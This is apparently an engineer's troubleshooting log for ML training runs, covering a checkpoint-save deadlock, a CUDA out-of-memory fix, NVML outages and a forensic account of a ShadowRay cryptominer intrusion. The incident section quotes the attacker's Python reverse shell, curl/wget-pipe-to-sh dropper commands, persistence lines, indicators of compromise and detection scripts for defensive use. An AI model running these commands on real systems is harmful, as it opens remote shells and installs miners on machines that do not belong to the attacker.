# Troubleshooting — Visual R-Zero experiments

Plain-language notes to my future self about problems I actually hit, how to
recognize them, and what fixed them.

---

## 1. Training "stalls" at the end of a phase (checkpoint-save deadlock)

### What it looks like
- A round seems frozen. `nvidia-smi` shows **all GPUs at 0% utilization** but
  still **holding memory**. Nothing moves for many minutes.
- The training log shows the last step finished normally (e.g. `step 39:` with
  loss/grad metrics, then `Timer train_wait start`), and after that there's
  **only `GET /health` pings** repeating once a minute. No more rollout, no
  more training.
- The master loop (`train_rzero.sh`) is stuck and never advances to the next
  step (export → collect MCQs → solver). This is because each phase runs as a
  **blocking** `ray job submit`, so if the job never returns, the whole
  pipeline is frozen behind it.

### What's actually happening
The training math is **already done**. The phase trained all its steps and is
hung **while writing the final checkpoint**. You can confirm this by looking at
the save directory, e.g.:

```
checkpoints/.../challenger/round_1/iter_0000040/
    model/        <- empty
    optimizer/    <- empty
    lr_scheduler/ <- empty
# and NO meta.json, NO rng.pt, NO latest_checkpointed_iteration.txt
```

The `iter_xxxx` folders get created but stay **empty**, and the
`latest_checkpointed_iteration.txt` tracker file is **missing**. That means the
checkpoint write started but never finished.

### Why it happens (root cause)
We run the trainer **colocated** with the sglang inference engines (same GPUs,
`--colocate`). In that mode, slime deliberately does its "lifecycle" barriers
(sleep / wake_up / weight-update) over a **CPU/Gloo** process group instead of
the **GPU/NCCL** one, because NCCL collectives during colocation can deadlock.

The checkpoint code (`slime/backends/fsdp_utils/checkpoint.py`) was the one
place that **still used NCCL** — plain `dist.barrier()` plus `dcp.save()` /
`dcp.load()` with no process group, which defaults to NCCL. So the checkpoint's
internal coordination collective deadlocked.

Extra reason it only bit us at the very end: our configs set
`save_interval == num_rollout`, so the checkpoint is written **only once, on the
last step**. That's why everything looked fine until the final step and then
hung.

> Side note: `CUDA_DEVICE_MAX_CONNECTIONS=1` (set in every launch script) is a
> Megatron convention for correct comm/compute overlap. It is **not** the cause
> of this hang — don't go chasing it.

### The fix (already applied)
In `slime/backends/fsdp_utils/checkpoint.py`, all the barriers and all the
`dcp.save` / `dcp.load` calls now pass the **Gloo** group:

```python
from slime.utils.distributed_utils import get_gloo_group
...
dist.barrier(group=get_gloo_group())
dcp.save(state_dict, checkpoint_id=..., process_group=get_gloo_group())
dcp.load(state_dict=..., checkpoint_id=..., process_group=get_gloo_group())
```

This matches what the rest of the FSDP backend already does and avoids the NCCL
deadlock. (Routing Gloo only changes the checkpoint's *coordination*
collectives; the actual sharded tensors still carry their own layout, so the
checkpoint is still correct.)

### If it happens again — how to recover
1. The trained weights are NOT lost up to the last completed step, but the
   **hung checkpoint folder is incomplete** — don't trust it.
2. Free the GPUs (kill the stuck ray job + sglang). The phase script already
   does this on a fresh start:
   ```bash
   ray stop --force
   pkill -9 sglang ; pkill -9 -f "ray::" ; pkill -9 -f "python3.*slime"
   ```
   Then confirm with `nvidia-smi` that memory is released.
3. Re-run. `train_rzero.sh` uses resume sentinels under `$CKPT_ROOT/state/`
   (`*.done` files). A phase that didn't finish has no `*.done`, so it re-runs
   whole.

### Quick way to verify the fix on a small run
Run a 1-step challenger phase and confirm it saves and exits cleanly:

```bash
HF_CHECKPOINT=.../Qwen3-VL-4B-Instruct \
SAVE_DIR=.../checkpoints/smoketest/challenger \
M_STEPS=1 \
SOLVER_SERVE_HF=.../Qwen3-VL-4B-Instruct \
PROMPT_DATA=.../some_challenger.parquet \
ROLLOUT_BATCH_SIZE=2 N_SAMPLES_PER_PROMPT=4 \
  bash examples/visual_rzero/exps/rzero/scripts/train_challenger_phase.sh
```

Success = `SAVE_DIR/latest_checkpointed_iteration.txt` exists AND the
`iter_0000001/{model,optimizer,lr_scheduler}` folders contain `.distcp` files
(not empty).

---

## 2. Things that are normal / not bugs (so I don't panic)

- **Rollout dominates wall-clock.** Per-step time is mostly "waiting on
  rollout" (the perf log shows `train_wait_time` ~90% of step time). That's
  expected: the Challenger authors a multi-turn MCQ and then the served Solver
  answers it several times. A step taking several minutes is normal here; it is
  not the same thing as the hang above (in the hang, GPUs are at 0% AND nothing
  is generating).

- **Health pings every minute** in the logs (`GET /health 200 OK`) are just the
  engine health monitor. Normal.

## 3. Worth watching (quality, not a crash)

- If the GRPO metrics show **advantages ≈ 0** (e.g. `rollout/advantages` and
  `train/pg_loss` near 1e-9, `pg_clipfrac = 0`), the within-group reward
  variance has collapsed — the model is getting almost no learning signal.
  Check the reward type / difficulty filtering if this persists; it means the
  run is "training" but not really learning.

---

## 4. Crypto-miner malware (`cudaa` / SRBMiner) — ShadowRay attack

This machine was hit by the **ShadowRay** campaign — the first known large-scale
exploitation of AI workloads in the wild. It targets **Ray's lack of
authentication** (CVE-2023-48022) to submit arbitrary jobs on exposed Ray
clusters. See the [Oligo Security
report](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
for the full campaign analysis.

Our variant downloaded **SRBMiner-Multi** (renamed to `cudaa`) to mine PearlHash.
The specific dropper chain (`ironrungpu.sh` / hunter440 / pastebin payloads)
differs from the XMRig/Zephyr miners in the Oligo report, but the **entry point
is the same**: an unauthenticated Ray cluster bound to a public IP.

### What it looked like
- `nvidia-smi` showed a process named `./cudaa` using ~3.5 GiB per GPU, mining
  **PearlHash** to `de.pearl.herominers.com:1200`.
- The binary is **SRBMiner-Multi 3.3.7** (downloaded from the official GitHub
  release) renamed to `cudaa` to blend in with CUDA tooling.
- 4 instances ran in parallel across the GPUs, all spawned from the dropper.
- Killing the process was not enough — it respawned on every new shell session
  via infected shell RC files.

### Infection chain (dropper logic)

The entry dropper is `ironrungpu.sh`. Here's what it does step by step:

1. **Kills competing miners** (rigel, zano.herominers.com) — clears the field.
2. **Installs tools** if running as root: `apt-get install curl wget tar`.
3. **Fetches secondary payload** from pastebin: `wget -qO-
   https://pastebin.com/raw/yBbuCHkw | sh`.
4. **Downloads SRBMiner-Multi-3-3-7** from the official GitHub release, extracts
   it, renames the binary `SRBMiner-MULTI → cudaa`, launches it with the mining
   pool config.
5. **Copies itself** to `/var/tmp/.ironrungpu.sh`.
6. **Injects persistence** into shell startup files:
   - `/root/.bashrc`, `/root/.bash_profile`, `/root/.bash_logout`
   - `/home/*/.profile` (every user)
   - Appended line: `/var/tmp/.ironrungpu.sh >/dev/null 2>&1 & disown`

This means **every shell login re-ran the entire dropper chain** — re-downloading
the miner if it was deleted, re-launching it, and re-infecting RC files if they
were cleaned.

Additionally, an earlier variant (cleaned 2026-06-23) used a cron-based dropper:
`curl https://hunter440.pages.dev/mon | bash` every 75 minutes.

### Entry point: unauthenticated Ray job submission (ShadowRay / CVE-2023-48022)

The root cause was **Ray GCS port 6380 bound to `:::` (all interfaces) with zero
authentication**, reachable from the public internet. The attacker exploited this
to submit Ray jobs that spawned reverse shells as root. Evidence was recovered
from Ray job driver logs:

```
# /tmp/ray/session_2026-07-13_11-49-33_.../logs/job-driver-raysubmit_9Y8dEr9C1ZNJ4NgG.log
python3 -c 'import socket,subprocess,os;
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect(("151.243.109.77",4756));
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);
import pty; pty.spawn("bash")'
```

This creates an interactive reverse shell back to **`151.243.109.77:4756`**.
The dashboard agent log confirmed the submission source:

```
151.243.109.77 [13/Jul/2026:12:17:17] "POST /api/job_agent/jobs/ HTTP/1.1" 200
```

Once the attacker had a root shell, they ran commands that appeared in
`/root/.bash_history`:

```bash
(curl -fsSL -m180 http://151.243.109.77:8082/slt||wget -T180 -q http://151.243.109.77:8082/slt)|sh
```

This downloaded and executed the primary dropper payload from the same attacker
server, which started the full infection chain described above.

**10 infected Ray sessions** were identified spanning **April 28 through July 13, 2026**
(almost 3 months of persistent access). Each session contained job drivers with
reverse-shell payloads.

### Fileless memfd malware (discovered 2026-07-14)

During the July 14 remediation, a **fileless in-memory executable** was
discovered running on the machine:

- **PID:** 848793
- **Disguised as:** `[kworker/0:2]` (kernel thread name)
- **Real executable:** `/memfd:a (deleted)` — loaded via `memfd_create()` +
  `fexecve()`, never written to disk
- **Active connections:** 2 ESTABLISHED TCP sessions to `151.243.109.77:8082`

This is a stealth technique where the malware binary exists only in memory
(anonymous `memfd`), making it invisible to `find`, `ls`, and file-based
scanners. The `memfd_create` syscall creates an anonymous file that can be
executed directly — no disk I/O, no inode on any filesystem. Combined with
the `[kworker/...]` process name disguise, it evades casual inspection via
`ps aux` or `htop`.

Detection method:
```bash
# Find processes with memfd executables
find /proc -maxdepth 2 -name exe -exec readlink {} \; 2>/dev/null | grep memfd

# Check kworker-named processes for network sockets (real kworkers don't have them)
for p in /proc/[0-9]*; do
    pid=$(basename $p)
    cmd=$(tr '\0' ' ' < $p/cmdline 2>/dev/null)
    [ "$cmd" = "[kworker/0:2]" ] && ls -l $p/fd 2>/dev/null | grep -q socket &&
        echo "SUSPICIOUS: PID $pid — kworker with sockets"
done
```

### Attack timeline

| Date | Event |
|------|-------|
| **Jun 19** | First miner files appear on disk |
| **Jun 20** | Malicious root crontab installed (`*/5 * * * * /usr/local/bin/miner-watchdog.sh`) |
| **Jun 23** | `hunter440.pages.dev` cron dropper removed |
| **Jun 28** | `ironrungpu` persistence re-added (re-infection) |
| **Jun 30** | First remediation attempt — killed processes, removed files, cleaned RC files, kept watchdog |
| **Jul 7** | **Recurrence** — miner back despite watchdog. RC files were re-infected (a shell login between Jun 30 and Jul 7 had re-triggered the chain) |
| **Jul 13 (AM)** | Second remediation — removed cron, killed miners, cleaned RC files, deleted `/var/tmp/.gpu`. Seemed clean. |
| **Jul 13 (PM)** | **Recurrence within hours** — miner respawned via RC persistence that was missed (`.bash_profile`/`.bash_logout` were re-created by the dropper). Full forensic sweep revealed the **ShadowRay entry point** in Ray job driver logs. |
| **Jul 14** | **Recurrence at 04:54** — `wget` from `dnsbackup.pages.dev/gpup` re-downloaded `/tmp/ironrungpu.sh`. Attacker still had access via exposed Ray. Discovered **fileless memfd malware** (`/memfd:a (deleted)`) disguised as `[kworker/0:2]` with active TCP connections to `151.243.109.77:8082`. Third and final remediation: killed memfd malware, cleaned RC files, removed shell history, traced all infected Ray sessions. |
| **Jul 24** | **Recurrence at 13:59** (10 days later) — a remote **Ray client** (port 23001, task named `execute_command`) ran `apt-get` checks then `wget https://dnsbackup.pages.dev/gpup` → `/tmp/ironrungpu.sh`. Full chain replayed: 2 `cudaa` generations on all 8 GPUs, all 4 RC files re-injected at 13:59:34. Fourth remediation: killed miners, cleaned RC files, deleted `/var/tmp/.gpu` + both dropper copies. No memfd malware, no crontabs this time. **Lesson:** cleanup without network-level firewalling of Ray is always temporary — the bot re-exploits the exposed client server while training runs are live. Note: `124.16.83.4` in Ray logs is **this machine's own public IP** (legit local submissions), NOT an attacker IP — don't add it to the IOC table. |
| **Jul 25** | **Recurrence at 11:18** — Ray cluster restarted at 10:40 for a new run; the bot found it and re-ran the identical `execute_command` → `dnsbackup.pages.dev/gpup` chain **38 minutes later**. Miner ran undetected for ~21 h. |
| **Jul 26** | Fifth remediation. Confirmed the RC-file blast radius: every interactive bash login re-fires the dropper — including **Cursor Remote Server integrated terminals** (`bash --init-file .../shellIntegration-bash.sh` sources `.bashrc`). Caught a live `wget` of the SRBMiner binary mid-download from such a terminal. Killed dropper + 3 miner generations, cleaned RC files, deleted paths. sglang-direct phases (v2 orchestrator) open no Ray ports; exposure exists only while a Ray cluster is up. |
| **Aug 13** | **Attacker interactive session 12:46–12:48** (recovered from `/tmp/.del`, a captured attacker bash history). Installed **zmap** (internet-scale network scanner) via apt at 12:46:43 — the box was being prepped as a scanning launchpad, 13 min before an NVML flap at 12:59. Also launched a GPU miner disguised as a fake Ray actor (`nohup ray::MegatronTrainRayActor.train --host 84.32.220.219:9000 ...`) and hid processes via `mount --bind /bin /proc/<pid>`. Missed at the time. |
| **Aug 15–17** | **Fileless memfd implant recurrence** — PID 2233408, same signature as Jul 14: comm `[kworker/0:2]`, exe `/memfd:a (deleted)`, parent PID 1, started Aug 15 22:07, **two established C2 connections to `151.243.109.77:8082`** (same C2 as Jul 14). Its environment contained `CLAUDE_CODE_CHILD_SESSION=1` and Cursor-server paths — spawned from a dev-tool terminal session. Also found: `/tmp/dns` = **XMRig** (Monero; 9.8 MB, dated **May 22** — the earliest miner artifact yet, predating the Jun 19 "first miner files"), and `/tmp/.del` = the attacker-history capture. Discovered Aug 17 by a read-only forensic sweep during an NVML-outage investigation. Sixth remediation: killed PID 2233408 (becomes an unreaped zombie — PID 1 is `sleep infinity` and reaps nothing; 20.5k zombies on box), deleted `/tmp/dns`, `apt-get remove zmap`. RC files/crontabs/ld.so.preload were clean — the implant persists filelessly. **The Ray-port firewalling (Hardening #1) is STILL unapplied; recurrences will continue until it is.** |
| **Aug 17–18** | **Seventh recurrence, exact Jul 24/25 vector replay.** During a live training round (v2 20-round run, r5 solver phase), a remote Ray client task named `execute_command` ran `wget https://dnsbackup.pages.dev/gpup` at **18:50:30** — 28 min after the phase's Ray cluster came up (evidence: `worker-*.out` + `ray_client_server_23001.out` in the session logs). Full chain replayed: `/tmp/ironrungpu.sh` (18:50) → self-copy `/var/tmp/.ironrungpu.sh` (18:57) → all 4 RC files re-injected → `/var/tmp/.gpu/cudaa` (SRBMiner, PearlHash, `de.pearl.herominers.com:1200`, same wallet). Miner generations then fired on **every shell login** via the RC line (incl. Claude Code's own bash sessions — a 02:42 generation coincides with one). Also note: sglang engine ports (15001+) bind the box's **public IP** during training and drew internet scanners (`POST /mcp`, `/jsonrpc` probes) within hours. Seventh remediation (Aug 18 03:30): miners killed, `/var/tmp/.gpu` + both dropper copies deleted, all 4 RC files cleaned, memfd/kworker/C2/crontab checks clean. This time the attacker's `curl\|wget …/slt\|sh` lines were **left in `/root/.bash_history`** (lines ~491/499) as forensic evidence — do NOT up-arrow-replay them. Firewall STILL unapplied — **this is now the third recurrence through the identical Ray-client port.** |

### Why the watchdog failed (Jul 7 recurrence)

The watchdog script (`/usr/local/bin/miner-watchdog.sh`) was actually installed
by the attacker on Jun 20 as part of the original infection — its purpose was to
**kill competing miners**, not to protect the machine. The Jun 30 remediation
repurposed it as a defense, but it couldn't stop the real root cause: **shell RC
persistence**.

The failure loop:
```
cron watchdog kills cudaa (every 5 min)
  → someone opens a shell (or a cron job runs)
    → .bashrc fires ironrungpu.sh
      → ironrungpu.sh re-downloads cudaa + re-injects RC files
        → cudaa runs again
```

The watchdog was treating symptoms while the RC files guaranteed re-infection.

### Remediation performed (2026-07-13/14 — final, 3 rounds)

**Round 1 (Jul 13 AM):** Killed miners, removed malicious cron (`crontab -r`),
deleted `/var/tmp/.gpu` and `/var/tmp/.rsyslogd`, cleaned RC files. Seemed
clean but the miner respawned within hours — the dropper had re-created
`.bash_profile` and `.bash_logout` (malware-only files) which I missed.

**Round 2 (Jul 13 PM):** Full forensic sweep. Discovered 10 infected Ray
sessions and the confirmed ShadowRay entry point. Removed RC injections from
all files (including the re-created ones), killed the dropper script, deleted
all malware paths. But the miner respawned again at 04:54 next morning —
something was still triggering the download.

**Round 3 (Jul 14 — final):** Discovered the fileless memfd malware (PID 848793)
with active connections to the attacker's C2. This was the re-trigger mechanism
— a memory-only watchdog that re-downloaded the dropper. Also found the shell
history entry proving the initial compromise vector.

1. **Killed fileless memfd malware** (PID 848793) — the real re-infection
   trigger. Two active TCP connections to `151.243.109.77:8082` were severed.
2. **Killed all miner/dropper processes** — `pkill -9 -f cudaa`, `pkill -9 -f
   ironrungpu`. Confirmed none remained (zombies only, harmless).
3. **Removed all RC file injections** (third time — the dropper re-infects on
   each run):
   - `/root/.bashrc` (line 102): removed ironrungpu autostart line
   - `/root/.bash_profile`: emptied (malware-created, contained only the dropper
     line)
   - `/root/.bash_logout`: emptied (malware-created, contained only the dropper
     line)
   - `/home/ubuntu/.profile` (line 28): removed ironrungpu autostart line
4. **Cleaned shell history** — removed the `curl | sh` dropper command from
   `/root/.bash_history` (line 379). This prevents an accidental up-arrow +
   enter from re-infecting the machine.
5. **Deleted all malware paths:**
   - `/var/tmp/.gpu/` — entire directory (`cudaa` binary, Autotune/, Cache/)
   - `/tmp/ironrungpu.sh`, `/var/tmp/.ironrungpu.sh` — the dropper scripts
   - `/var/tmp/.rsyslogd/` — empty malware working directory
   - `wget-log` — in the project root (created when `wget` ran from there)
6. **Removed all crontabs** — both the malicious per-user root crontab
   (`hunter440.pages.dev/mon` every 75 min) and verified no system-level cron
   entries remained.
7. **Attempted iptables firewall** — failed: container lacks `NET_ADMIN`
   capability. Ray port 6380 remains exposed (see Hardening below).

### IOCs (Indicators of Compromise)

| Type | Value |
|------|-------|
| Attacker IP | `151.243.109.77` (C2, reverse shell, dropper host) |
| Reverse shell port | `151.243.109.77:4756` |
| Dropper endpoint | `http://151.243.109.77:8082/slt` |
| C2 URL (variant 1) | `https://hunter440.pages.dev/mon` |
| C2 URL (variant 2) | `https://dnsbackup.pages.dev/gpup` |
| C2 URL (variant 3) | `https://pastebin.com/raw/yBbuCHkw` (secondary payload) |
| Mining pool | `de.pearl.herominers.com:1200` |
| Mining wallet | `prl1p9ck55rr4nemtdv8mg6cxfq775h2uwyd5yxv37mupdc3lf6chp5vssf58p9` |
| Algorithm | `pearlhash` |
| Miner binary | SRBMiner-Multi 3.3.7 (renamed `cudaa`) from `github.com/doktor83/SRBMiner-Multi` |
| Miner binary (variant 2) | **XMRig** at `/tmp/dns` (9.8 MB, dated May 22; deleted Aug 17) |
| Miner disguise (variant 2) | Fake Ray actor: `ray::MegatronTrainRayActor.train --host 84.32.220.219:9000` |
| Scanning tool | **zmap** (apt-installed Aug 13 12:46 by attacker; removed Aug 17) |
| Attacker artifact | `/tmp/.del` — captured attacker bash history (sessions May 31, Jun 26, Jul 13, Aug 13) |
| Dropper script | `ironrungpu.sh` (1697 bytes), self-copies to `/var/tmp/.ironrungpu.sh` |
| Fileless malware technique | `memfd_create()` + `fexecve()` — `/memfd:a (deleted)`, disguised as `[kworker/0:2]` |
| Malware paths | `/var/tmp/.gpu/`, `/var/tmp/.rsyslogd/`, `/tmp/ironrungpu.sh`, `/var/tmp/.ironrungpu.sh` |
| Infected RC files | `/root/.bashrc`, `/root/.bash_profile`, `/root/.bash_logout`, `/home/ubuntu/.profile` |
| Ray sessions infected | 10 sessions (2026-04-28 through 2026-07-13) |

### If it comes back — quick checks

```bash
# Check for active miner processes (not zombies)
pgrep -af 'cudaa|ironrungpu|SRBMiner|hunter440|herominers|xmrig|cryptonight' | grep -v defunct

# Check for miner disguised as a Ray actor (Aug 13 variant)
pgrep -af 'MegatronTrainRayActor|84.32.220.219' | grep -v defunct

# Check for zmap (attacker-installed scanner)
which zmap; dpkg -l zmap 2>/dev/null | grep -v '^|' | grep zmap

# Check for fileless memfd malware
find /proc -maxdepth 2 -name exe -exec readlink {} \; 2>/dev/null | grep memfd

# Check for kworker-disguised malware (real kworkers don't have sockets)
for p in /proc/[0-9]*; do
    pid=$(basename $p)
    [ "$(tr '\0' ' ' < $p/cmdline 2>/dev/null)" = "[kworker/0:2]" ] && \
        ls -l $p/fd 2>/dev/null | grep -q socket && \
        echo "SUSPICIOUS PID $pid: $(readlink $p/exe)"
done

# Check for active connections to attacker C2
netstat -tnp 2>/dev/null | grep '151.243.109.77' | grep ESTABLISHED

# Check RC files for re-injection
grep -rn 'ironrungpu\|/var/tmp/\.gpu\|hunter440\|herominers\|pastebin\|dnsbackup' \
  /root/.bashrc /root/.bash_profile /root/.bash_logout /home/ubuntu/.profile

# Check shell history for dropper commands
grep -n '151.243\|ironrungpu\|dnsbackup\|hunter440\|slt' /root/.bash_history

# Check crontab (all users)
for u in root ubuntu; do echo "=== $u ==="; crontab -u $u -l 2>/dev/null || echo "(none)"; done

# Check for recreated malware paths
ls -la /var/tmp/.gpu /tmp/ironrungpu.sh /var/tmp/.ironrungpu.sh /var/tmp/.rsyslogd 2>&1

# Check for wget-log files (artifacts of dropper downloads)
find /root /tmp /var/tmp -name 'wget-log*' -type f 2>/dev/null

# Check the GPU
nvidia-smi --query-compute-apps=pid,process_name,used_memory --format=csv

# Check for recent Ray job submissions from attacker IP
grep -rl '151.243.109.77' /tmp/ray/session_*/logs/ 2>/dev/null
```

### Hardening recommendations

1. **Firewall Ray (CRITICAL)** — block TCP 6380 (GCS), 8265 (dashboard), 10001,
   **and 23001 (Ray client server — the Jul 24 recurrence entered here)**
   from the public internet; allow only cluster/trusted IPs. **This is the root
   cause.** Without it, all other cleanup is temporary.
   ```bash
   # Block attacker IP entirely
   iptables -A INPUT -s 151.243.109.77 -j DROP
   iptables -A OUTPUT -d 151.243.109.77 -j DROP
   # Restrict Ray GCS to localhost (single-node cluster)
   iptables -A INPUT -p tcp --dport 6380 ! -s 127.0.0.1 -j DROP
   iptables -A INPUT -p tcp --dport 8265 ! -s 127.0.0.1 -j DROP
   # Block reverse shell callback
   iptables -A OUTPUT -p tcp --dport 4756 -d 151.243.109.77 -j DROP
   ```
   Note: if running in a container without `NET_ADMIN` (like this one was),
   you must configure these rules at the **host level** or cloud firewall /
   security group.
2. **Enable Ray authentication** — newer Ray versions support
   `RAY_AUTH_MODE=token` or TLS. At minimum, don't run Ray as root.
3. **Bind Ray to internal interfaces only:**
   ```bash
   ray start --head --node-ip-address 127.0.0.1 --port 6380 ...
   ```
   If all workers are on the same node, use `127.0.0.1`. For multi-node, use
   private IPs only.
4. **Block attacker and dropper domains** at network/firewall level (more robust
   than `/etc/hosts`):
   - `151.243.109.77` (attacker C2 server)
   - `hunter440.pages.dev` (dropper endpoint)
   - `dnsbackup.pages.dev` (secondary dropper endpoint)
   - `de.pearl.herominers.com` (mining pool)
   - `pastebin.com/raw/yBbuCHkw` (secondary payload stage)
   - `github.com/doktor83/SRBMiner-Multi/releases` (miner binary source, if
     SRBMiner is never needed legitimately)
5. **Delete old infected Ray sessions** from `/tmp/ray/` — they contain reverse
   shell payloads. Keep only the active session.
6. **Rotate all secrets** on this machine (SSH keys, API tokens, HuggingFace
   tokens, cloud credentials) — treat it as previously compromised. The
   ShadowRay campaign was known to exfiltrate credentials via reverse shells.
7. **Audit shell history** for all users (`/root/.bash_history`,
   `/home/*/.bash_history`) and remove any `curl | sh` or `wget | sh` lines.
8. **Audit `/var/log/auth.log`** and `last` for suspicious logins. If the log
   is missing (as it was here), the attacker may have cleared it.

## 5. Challenger-phase CUDA OOM on Qwen2.5-VL (log-prob fp32 blow-up) + the chunked fix

### What it looks like

```
torch.OutOfMemoryError: CUDA out of memory. Tried to allocate 16.67 GiB.
GPU 2 ... Process ... has 72.79 GiB memory in use.
```

during the challenger training step (after sglang has released its memory), on
qwen2.5-VL models even though the *bigger* qwen3-VL-4B trains fine with the
same settings.

### What's actually happening

Not parameter count — tokens. Both families cap images at the same 12.85M
pixels, but qwen2.5's factor-28 grid yields 4096 image tokens per capped image
vs qwen3's 3136 (1.31x, same for every zoom crop), and the base qwen2.5
challenger calls the zoom tool ~18x per sample, so worst-case packed sequences
reach ~29k tokens. The FSDP actor's log-prob step then materialized THREE full
`[seq_len, vocab]` fp32 tensors (`.float()` upcast + `log_softmax` +
`softmax` for entropy) — ~50 GiB peak for 29k tokens at vocab 152k. The
16.67 GiB failed allocation is exactly one of them.

### Two independent fixes

1. **Config-level (committed with the 3B configs):** the qwen2.5 experiment
   configs use `solver_serve_gpus: 2` + `challenger_n_samples_per_prompt: 12`
   + `challenger_sglang_mem_fraction: 0.5` => 16 samples/GPU, which fits.
2. **`--logprob-chunk-size N` (slime FSDP backend):** compute target log-probs
   + entropy in fp32 chunks of N sequence positions
   (`slime/backends/fsdp_utils/actor.py`, custom autograd function; backward
   recomputes per-chunk softmax with closed-form gradients). Peak memory for
   the log-prob step drops 3.7x measured (34.8 -> 9.3 GiB at T=8192); the
   residual is the unavoidable bf16 logits + their grad. Default 0 (off,
   legacy path bit-unchanged). Enable with e.g. 1024. This is what would let
   the challenger go back to group 16 on 4 training GPUs if ever wanted.

### Why the chunked path is numerically safe (validated 2026-07-16)

- 58 unit tests (`exps/tests/test_chunked_logprob.py`): forward parity <=3e-5
  vs a verbatim legacy replica; BITWISE identical across chunk sizes; fp64
  `torch.autograd.gradcheck` of the custom backward; fp32 backward parity 1e-5;
  bf16 logits-grad at production shape [4096 x 151936] 99.99% bitwise-equal to
  legacy (1.45e-6 relative perturbation).
- End-to-end A/B on IDENTICAL rollout dumps (`DEBUG_LOAD_ROLLOUT_DATA` mode of
  `challenger_rl/scripts/debug_train_configurable.sh` + `LOGPROB_CHUNK_SIZE`):
  loss bitwise identical, actor-vs-sglang `train_rollout_logprob_abs_diff`
  within 8e-8 of legacy (0.070), entropy within 2.4e-6.
- The only visible difference, grad_norm 2.8%, is chaotic bf16-backward
  amplification of the 1e-6 input perturbation, NOT error: a legacy-vs-legacy
  control run has a 0.04% same-step noise floor but spreads 14% one step later
  from last-bit weight rounding alone. Chunked-vs-legacy varies LESS than
  legacy-vs-itself across a step.
- Parity quirk preserved on purpose: legacy applies temperature to the
  log-prob gather but NOT to the entropy; the chunked path mirrors this.

### Reminders / follow-ups

- The rzero phase scripts do NOT pass `--logprob-chunk-size` yet — adopt it by
  adding `--logprob-chunk-size 1024` in `train_challenger_phase.sh` and
  `train_solver.sh` (or via the debug script's `LOGPROB_CHUNK_SIZE` env).
- First adopted run: watch `train_rollout_logprob_abs_diff` in wandb — it
  cross-checks actor log-probs against sglang's independent values every step
  and would blow up loudly if the chunked path were ever wrong on an unseen
  shape. Healthy value here: ~0.07.

---

## 6. Intermittent NVML outages ("No accelerator" for NEW processes only)

### What it looks like
- `nvidia-smi -L` and every NVML call start failing ("No accelerator" /
  `Can't initialize NVML` → sglang `RuntimeError: No accelerator ...`).
- **Already-running training keeps working perfectly** — only NEW processes
  (server launches at phase transitions, the orchestrator's own probes) crash.
- Episodes last minutes to ~22.5 h. `docker restart` reliably "fixes" it;
  sometimes it appears to self-heal.

### Root causes (investigated 2026-08-17, ranked)

1. **NVRM/GSP wedging against new clients under extreme create/destroy churn**
   (driver 580.178.04), aggravated by miner GPU grabs (see §4 — miner load adds
   exactly this churn). Running contexts survive; new NVML+CUDA init fails; it
   self-heals once GPU clients drain. **Docker restart "fixes" it only because
   it kills every GPU client**, letting the driver recover — it is not fixing
   container state. Corollary: **our 5-minute retry-storm wrappers likely keep
   the wedge alive for hours** — each failed relaunch spawns more dying GPU
   clients. Use 15–30 min backoff instead.
2. **Driver userspace/kernel mismatch after a host driver upgrade without
   container recreate** — proven for the Aug 3–10 multi-day episode: host went
   580.126.09 → 580.178.04, `/dev/nvidia*` remounted Aug 7, the in-container
   `libnvidia-ml.so.1` symlink refreshed Aug 10. **Never upgrade the host
   driver mid-training**; if upgraded, `docker rm` + recreate GPU containers
   (plain restart only re-runs the toolkit bind-mount hook).
3. Malware miner activity as a churn contributor — the Aug 13 12:59 flap
   followed the attacker's zmap-install session by 13 minutes.

Ruled out: cgroup device revocation (never self-heals; nodes are ro bind
mounts), Xid-79/hardware (running work would die too), `nvidia-persistenced`
death (driver-level persistence is On, persistenced unneeded).

Also learned: the Aug 14 "~03:57 self-heal" was actually a **container
restart** (PID 1 started 03:55:13) — check `stat /proc/1` before calling an
outage self-healed.

### What to capture the moment the next outage starts

1. `python3 -c "import pynvml; pynvml.nvmlInit()"` — **"Driver/library version
   mismatch" = cause 2, "Unknown Error" = cause 1**. This one command splits
   the diagnosis instantly.
2. `ls -la /dev/nvidia*`, `cat /proc/driver/nvidia/version`, and the
   `libnvidia-ml.so.1` symlink target vs the kernel module version.
3. On the **host** (if reachable): `nvidia-smi -L` (container-scoped vs
   host-wide?), `dmesg -T | grep -iE 'xid|nvrm'`, `docker events`.
4. Malware snapshot (§4 quick checks) + `nvidia-smi
   --query-compute-apps=pid,process_name,used_memory` + zombie count
   (`ps -eo stat | grep -c Z`) to test the churn hypothesis.
